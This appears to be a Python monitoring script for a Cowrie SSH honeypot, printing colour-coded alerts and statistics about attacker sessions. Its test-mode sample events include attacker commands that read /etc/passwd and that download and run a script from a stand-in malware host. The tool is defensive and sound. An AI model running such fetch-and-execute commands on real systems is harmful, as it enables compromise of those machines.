#!/usr/bin/env python3
"""
╔═══════════════════════════════════════════════════════════════════════════════╗
║                    🍯 SENTINEL-TRAP — Real-Time Watcher                      ║
║                                                                               ║
║  Monitors Cowrie honeypot JSON logs and displays color-coded security alerts  ║
║  in real-time. Designed for live demos and presentations.                     ║
║                                                                               ║
║  Usage:                                                                       ║
║    python3 sentinel_watcher.py                          # Watch default path  ║
║    python3 sentinel_watcher.py /path/to/cowrie.json     # Watch custom path   ║
║    python3 sentinel_watcher.py --test                   # Run with test data  ║
║    python3 sentinel_watcher.py --geoip                  # Enable GeoIP        ║
╚═══════════════════════════════════════════════════════════════════════════════╝
"""

import json
import os
import sys
import time
import signal
from datetime import datetime, timezone
from collections import defaultdict

# ---------------------------------------------------------------------------
# Optional: GeoIP lookups via ip-api.com (free, no API key needed)
# ---------------------------------------------------------------------------
GEOIP_ENABLED = False
try:
    import requests
    GEOIP_AVAILABLE = True
except ImportError:
    GEOIP_AVAILABLE = False

# ---------------------------------------------------------------------------
# ANSI Color Codes for Terminal Output
# ---------------------------------------------------------------------------
class Colors:
    """ANSI escape codes for rich terminal output."""
    RESET     = "\033[0m"
    BOLD      = "\033[1m"
    DIM       = "\033[2m"
    UNDERLINE = "\033[4m"

    # Foreground
    RED       = "\033[91m"
    GREEN     = "\033[92m"
    YELLOW    = "\033[93m"
    BLUE      = "\033[94m"
    MAGENTA   = "\033[95m"
    CYAN      = "\033[96m"
    WHITE     = "\033[97m"
    GRAY      = "\033[90m"

    # Background
    BG_RED    = "\033[41m"
    BG_GREEN  = "\033[42m"
    BG_YELLOW = "\033[43m"
    BG_BLUE   = "\033[44m"

# ---------------------------------------------------------------------------
# Configuration
# ---------------------------------------------------------------------------
# Default path to Cowrie JSON logs (Docker volume on GCP VM)
DEFAULT_LOG_PATH = "/var/lib/docker/volumes/cowrie-logs/_data/log/cowrie/cowrie.json"

# Polling interval in seconds (used when inotify is not available)
POLL_INTERVAL = 0.5

# GeoIP cache to avoid repeated lookups for the same IP
geoip_cache = {}

# ---------------------------------------------------------------------------
# Statistics Tracker
# ---------------------------------------------------------------------------
class Stats:
    """Tracks global statistics across all honeypot sessions."""

    def __init__(self):
        self.unique_ips = set()
        self.login_attempts = 0
        self.login_successes = 0
        self.commands_executed = 0
        self.files_downloaded = 0
        self.sessions_total = 0
        self.passwords = defaultdict(int)     # password -> count
        self.usernames = defaultdict(int)     # username -> count
        self.ip_attempts = defaultdict(int)   # ip -> count
        self.session_data = {}                # session_id -> {ip, start, events}
        self.start_time = datetime.now(timezone.utc)

    def print_summary(self):
        """Print a formatted statistics summary."""
        elapsed = (datetime.now(timezone.utc) - self.start_time).total_seconds()
        hours, remainder = divmod(int(elapsed), 3600)
        minutes, seconds = divmod(remainder, 60)

        print(f"\n{Colors.BOLD}{Colors.CYAN}{'═' * 70}{Colors.RESET}")
        print(f"{Colors.BOLD}{Colors.CYAN}  📊 SENTINEL-TRAP — SESSION STATISTICS{Colors.RESET}")
        print(f"{Colors.CYAN}{'═' * 70}{Colors.RESET}")
        print(f"  ⏱  Monitoring Duration  : {hours:02d}h {minutes:02d}m {seconds:02d}s")
        print(f"  🌐 Unique IPs           : {Colors.BOLD}{len(self.unique_ips)}{Colors.RESET}")
        print(f"  🔑 Login Attempts       : {Colors.YELLOW}{self.login_attempts}{Colors.RESET}")
        print(f"  ✅ Login Successes      : {Colors.GREEN}{self.login_successes}{Colors.RESET}")
        print(f"  💻 Commands Executed    : {Colors.MAGENTA}{self.commands_executed}{Colors.RESET}")
        print(f"  📥 Files Downloaded     : {Colors.RED}{self.files_downloaded}{Colors.RESET}")
        print(f"  📡 Total Sessions       : {self.sessions_total}")

        if self.passwords:
            print(f"\n  {Colors.BOLD}🔐 Top 10 Passwords:{Colors.RESET}")
            for pwd, count in sorted(self.passwords.items(), key=lambda x: -x[1])[:10]:
                bar = "█" * min(count, 30)
                print(f"      {Colors.YELLOW}{pwd:<25}{Colors.RESET} {bar} ({count})")

        if self.usernames:
            print(f"\n  {Colors.BOLD}👤 Top 10 Usernames:{Colors.RESET}")
            for user, count in sorted(self.usernames.items(), key=lambda x: -x[1])[:10]:
                bar = "█" * min(count, 30)
                print(f"      {Colors.CYAN}{user:<25}{Colors.RESET} {bar} ({count})")

        if self.unique_ips:
            print(f"\n  {Colors.BOLD}🌍 Top 10 Attacking IPs:{Colors.RESET}")
            for ip, count in sorted(self.ip_attempts.items(), key=lambda x: -x[1])[:10]:
                geo = get_geoip(ip) if GEOIP_ENABLED else ""
                geo_str = f" — {geo}" if geo else ""
                print(f"      {Colors.RED}{ip:<20}{Colors.RESET} ({count} attempts){geo_str}")

        print(f"{Colors.CYAN}{'═' * 70}{Colors.RESET}\n")


# Global stats instance
stats = Stats()

# ---------------------------------------------------------------------------
# GeoIP Lookup
# ---------------------------------------------------------------------------
def get_geoip(ip: str) -> str:
    """Look up the geographical location of an IP address."""
    if not GEOIP_ENABLED or not GEOIP_AVAILABLE:
        return ""

    if ip in geoip_cache:
        return geoip_cache[ip]

    try:
        resp = requests.get(f"http://ip-api.com/json/{ip}?fields=country,city,isp", timeout=3)
        if resp.status_code == 200:
            data = resp.json()
            if data.get("status") == "success" or "country" in data:
                result = f"🌍 {data.get('city', '?')}, {data.get('country', '?')} ({data.get('isp', '?')})"
                geoip_cache[ip] = result
                return result
    except Exception:
        pass

    geoip_cache[ip] = ""
    return ""

# ---------------------------------------------------------------------------
# Event Handlers
# ---------------------------------------------------------------------------
def handle_session_connect(event: dict):
    """Handle new SSH/Telnet connection."""
    src_ip = event.get("src_ip", "?.?.?.?")
    src_port = event.get("src_port", "?")
    session = event.get("session", "?")
    protocol = event.get("protocol", "ssh")
    timestamp = event.get("timestamp", "")

    stats.unique_ips.add(src_ip)
    stats.sessions_total += 1
    stats.ip_attempts[src_ip] += 1
    stats.session_data[session] = {
        "ip": src_ip,
        "start": timestamp,
        "events": 0
    }

    geo = get_geoip(src_ip)
    geo_str = f"\n      {Colors.DIM}{geo}{Colors.RESET}" if geo else ""

    print(
        f"  {Colors.BG_RED}{Colors.WHITE}{Colors.BOLD} 🔴 NEW CONNECTION {Colors.RESET} "
        f"{Colors.GRAY}[{timestamp}]{Colors.RESET}\n"
        f"      {Colors.RED}{Colors.BOLD}{src_ip}{Colors.RESET}:{src_port} "
        f"via {Colors.CYAN}{protocol.upper()}{Colors.RESET} "
        f"(Session: {Colors.DIM}{session[:8]}...{Colors.RESET})"
        f"{geo_str}"
    )
    print()


def handle_login_attempt(event: dict, success: bool = False):
    """Handle login attempt (success or failure)."""
    src_ip = event.get("src_ip", "?.?.?.?")
    username = event.get("username", "?")
    password = event.get("password", "?")
    timestamp = event.get("timestamp", "")
    session = event.get("session", "?")

    stats.login_attempts += 1
    stats.passwords[password] += 1
    stats.usernames[username] += 1

    if session in stats.session_data:
        stats.session_data[session]["events"] += 1

    if success:
        stats.login_successes += 1
        icon = "✅"
        label = "LOGIN SUCCESS"
        bg = Colors.BG_GREEN
        cred_color = Colors.GREEN
    else:
        icon = "⚠️ "
        label = "LOGIN ATTEMPT"
        bg = Colors.BG_YELLOW
        cred_color = Colors.YELLOW

    print(
        f"  {bg}{Colors.BOLD} {icon} {label} {Colors.RESET} "
        f"{Colors.GRAY}[{timestamp}]{Colors.RESET}\n"
        f"      {Colors.RED}{src_ip}{Colors.RESET} → "
        f"User: {cred_color}{Colors.BOLD}{username}{Colors.RESET} / "
        f"Pass: {cred_color}{Colors.BOLD}{password}{Colors.RESET}"
    )
    print()


def handle_command_input(event: dict):
    """Handle command executed by attacker."""
    src_ip = event.get("src_ip", "?.?.?.?")
    command = event.get("input", "?")
    timestamp = event.get("timestamp", "")
    session = event.get("session", "?")

    stats.commands_executed += 1

    if session in stats.session_data:
        stats.session_data[session]["events"] += 1

    print(
        f"  {Colors.BG_BLUE}{Colors.WHITE}{Colors.BOLD} 💻 COMMAND {Colors.RESET} "
        f"{Colors.GRAY}[{timestamp}]{Colors.RESET}\n"
        f"      {Colors.RED}{src_ip}{Colors.RESET} → "
        f"{Colors.MAGENTA}{Colors.BOLD}$ {command}{Colors.RESET}"
    )
    print()


def handle_file_download(event: dict):
    """Handle file download attempt by attacker."""
    src_ip = event.get("src_ip", "?.?.?.?")
    url = event.get("url", event.get("outfile", "?"))
    timestamp = event.get("timestamp", "")
    shasum = event.get("shasum", "?")

    stats.files_downloaded += 1

    print(
        f"  {Colors.BG_RED}{Colors.WHITE}{Colors.BOLD} 📥 FILE DOWNLOAD {Colors.RESET} "
        f"{Colors.GRAY}[{timestamp}]{Colors.RESET}\n"
        f"      {Colors.RED}{src_ip}{Colors.RESET} → "
        f"{Colors.RED}{Colors.BOLD}{url}{Colors.RESET}\n"
        f"      SHA256: {Colors.DIM}{shasum}{Colors.RESET}"
    )
    print()


def handle_session_closed(event: dict):
    """Handle session disconnect — print session summary."""
    session = event.get("session", "?")
    timestamp = event.get("timestamp", "")
    duration = event.get("duration", "?")

    session_info = stats.session_data.get(session, {})
    ip = session_info.get("ip", "?.?.?.?")
    events = session_info.get("events", 0)

    print(
        f"  {Colors.DIM}  ╚══ Session {session[:8]}... closed "
        f"({ip}, {events} events, {duration}s){Colors.RESET}"
    )
    print()


# ---------------------------------------------------------------------------
# Event Router
# ---------------------------------------------------------------------------
# Map Cowrie event IDs to handler functions
EVENT_HANDLERS = {
    "cowrie.session.connect":       handle_session_connect,
    "cowrie.login.success":         lambda e: handle_login_attempt(e, success=True),
    "cowrie.login.failed":          lambda e: handle_login_attempt(e, success=False),
    "cowrie.command.input":         handle_command_input,
    "cowrie.command.failed":        handle_command_input,
    "cowrie.session.file_download": handle_file_download,
    "cowrie.session.closed":        handle_session_closed,
}


def process_event(line: str):
    """Parse a JSON log line and route to the appropriate handler."""
    line = line.strip()
    if not line:
        return

    try:
        event = json.loads(line)
    except json.JSONDecodeError:
        return

    event_id = event.get("eventid", "")
    handler = EVENT_HANDLERS.get(event_id)

    if handler:
        handler(event)


# ---------------------------------------------------------------------------
# Log Tailing
# ---------------------------------------------------------------------------
def tail_log(filepath: str):
    """
    Tail a log file, processing new lines as they are appended.
    Uses polling (works on all platforms including Docker volumes).
    """
    print(f"  {Colors.DIM}📂 Watching: {filepath}{Colors.RESET}")
    print(f"  {Colors.DIM}⏳ Waiting for new events...{Colors.RESET}\n")

    # Wait for the file to exist
    while not os.path.exists(filepath):
        time.sleep(1)

    with open(filepath, "r") as f:
        # Seek to end of file — we only want NEW events
        f.seek(0, 2)

        while True:
            line = f.readline()
            if line:
                process_event(line)
            else:
                time.sleep(POLL_INTERVAL)


def replay_log(filepath: str):
    """Replay an entire log file (useful for analysis of past sessions)."""
    print(f"  {Colors.DIM}📂 Replaying: {filepath}{Colors.RESET}\n")

    if not os.path.exists(filepath):
        print(f"  {Colors.RED}❌ File not found: {filepath}{Colors.RESET}")
        sys.exit(1)

    with open(filepath, "r") as f:
        for line in f:
            process_event(line)

    stats.print_summary()


# ---------------------------------------------------------------------------
# Test Mode — Generate Fake Events for Demo
# ---------------------------------------------------------------------------
def run_test_mode():
    """Generate sample events to verify the watcher works correctly."""
    print(f"\n  {Colors.YELLOW}{Colors.BOLD}🧪 TEST MODE — Generating sample events...{Colors.RESET}\n")
    time.sleep(0.5)

    test_events = [
        {
            "eventid": "cowrie.session.connect",
            "timestamp": "2026-04-10T18:00:01.123456Z",
            "src_ip": "185.220.101.42",
            "src_port": 48923,
            "session": "a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6",
            "protocol": "ssh"
        },
        {
            "eventid": "cowrie.login.failed",
            "timestamp": "2026-04-10T18:00:03.456789Z",
            "src_ip": "185.220.101.42",
            "session": "a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6",
            "username": "root",
            "password": "admin123"
        },
        {
            "eventid": "cowrie.login.failed",
            "timestamp": "2026-04-10T18:00:05.789012Z",
            "src_ip": "185.220.101.42",
            "session": "a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6",
            "username": "admin",
            "password": "password"
        },
        {
            "eventid": "cowrie.login.success",
            "timestamp": "2026-04-10T18:00:07.012345Z",
            "src_ip": "185.220.101.42",
            "session": "a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6",
            "username": "root",
            "password": "password123"
        },
        {
            "eventid": "cowrie.command.input",
            "timestamp": "2026-04-10T18:00:12.345678Z",
            "src_ip": "185.220.101.42",
            "session": "a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6",
            "input": "cat /etc/passwd"
        },
        {
            "eventid": "cowrie.command.input",
            "timestamp": "2026-04-10T18:00:15.678901Z",
            "src_ip": "185.220.101.42",
            "session": "a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6",
            "input": "wget http://malware.example.com/bot.sh"
        },
        {
            "eventid": "cowrie.session.file_download",
            "timestamp": "2026-04-10T18:00:16.012345Z",
            "src_ip": "185.220.101.42",
            "session": "a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6",
            "url": "http://malware.example.com/bot.sh",
            "shasum": "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"
        },
        {
            "eventid": "cowrie.command.input",
            "timestamp": "2026-04-10T18:00:20.345678Z",
            "src_ip": "185.220.101.42",
            "session": "a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6",
            "input": "chmod +x bot.sh && ./bot.sh"
        },
        {
            "eventid": "cowrie.session.connect",
            "timestamp": "2026-04-10T18:01:01.123456Z",
            "src_ip": "103.45.67.89",
            "src_port": 55123,
            "session": "f1e2d3c4b5a6f7e8d9c0b1a2f3e4d5c6",
            "protocol": "ssh"
        },
        {
            "eventid": "cowrie.login.failed",
            "timestamp": "2026-04-10T18:01:03.456789Z",
            "src_ip": "103.45.67.89",
            "session": "f1e2d3c4b5a6f7e8d9c0b1a2f3e4d5c6",
            "username": "ubuntu",
            "password": "ubuntu"
        },
        {
            "eventid": "cowrie.session.closed",
            "timestamp": "2026-04-10T18:02:00.000000Z",
            "session": "a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6",
            "duration": 119
        },
        {
            "eventid": "cowrie.session.closed",
            "timestamp": "2026-04-10T18:02:30.000000Z",
            "session": "f1e2d3c4b5a6f7e8d9c0b1a2f3e4d5c6",
            "duration": 89
        },
    ]

    for event in test_events:
        line = json.dumps(event)
        process_event(line)
        time.sleep(0.3)  # Simulate real-time delay for demo effect

    stats.print_summary()


# ---------------------------------------------------------------------------
# Banner
# ---------------------------------------------------------------------------
def print_banner():
    """Print the Sentinel-Trap startup banner."""
    banner = f"""
{Colors.CYAN}{Colors.BOLD}
  ╔═══════════════════════════════════════════════════════════════════════╗
  ║                                                                       ║
  ║   🍯  ███████╗███████╗███╗   ██╗████████╗██╗███╗   ██╗███████╗██╗    ║
  ║       ██╔════╝██╔════╝████╗  ██║╚══██╔══╝██║████╗  ██║██╔════╝██║    ║
  ║       ███████╗█████╗  ██╔██╗ ██║   ██║   ██║██╔██╗ ██║█████╗  ██║    ║
  ║       ╚════██║██╔══╝  ██║╚██╗██║   ██║   ██║██║╚██╗██║██╔══╝  ██║    ║
  ║       ███████║███████╗██║ ╚████║   ██║   ██║██║ ╚████║███████╗███████╗║
  ║       ╚══════╝╚══════╝╚═╝  ╚═══╝   ╚═╝   ╚═╝╚═╝  ╚═══╝╚══════╝╚══════╝║
  ║                       T R A P   🪤   W A T C H E R                    ║
  ║                                                                       ║
  ╚═══════════════════════════════════════════════════════════════════════╝
{Colors.RESET}
  {Colors.DIM}Real-time SSH Honeypot Monitor | Cowrie JSON Log Analyzer{Colors.RESET}
  {Colors.DIM}Press Ctrl+C at any time to view statistics and exit.{Colors.RESET}
"""
    print(banner)


# ---------------------------------------------------------------------------
# Signal Handler — Print Stats on Ctrl+C
# ---------------------------------------------------------------------------
def signal_handler(sig, frame):
    """Handle Ctrl+C gracefully — print stats and exit."""
    stats.print_summary()
    print(f"  {Colors.DIM}👋 Sentinel-Trap Watcher shutting down.{Colors.RESET}\n")
    sys.exit(0)


# ---------------------------------------------------------------------------
# Main Entry Point
# ---------------------------------------------------------------------------
def main():
    signal.signal(signal.SIGINT, signal_handler)

    global GEOIP_ENABLED

    # Parse arguments
    args = sys.argv[1:]

    if "--help" in args or "-h" in args:
        print(__doc__)
        sys.exit(0)

    if "--geoip" in args:
        if GEOIP_AVAILABLE:
            GEOIP_ENABLED = True
            args.remove("--geoip")
        else:
            print(f"  {Colors.YELLOW}⚠  GeoIP requires 'requests'. Install: pip install requests{Colors.RESET}")
            args.remove("--geoip")

    print_banner()

    if GEOIP_ENABLED:
        print(f"  {Colors.GREEN}🌍 GeoIP enrichment: ENABLED{Colors.RESET}\n")

    # Test mode
    if "--test" in args:
        run_test_mode()
        return

    # Replay mode
    if "--replay" in args:
        args.remove("--replay")
        filepath = args[0] if args else DEFAULT_LOG_PATH
        replay_log(filepath)
        return

    # Live tail mode (default)
    filepath = args[0] if args else DEFAULT_LOG_PATH
    print(f"{'─' * 70}")
    tail_log(filepath)


if __name__ == "__main__":
    main()
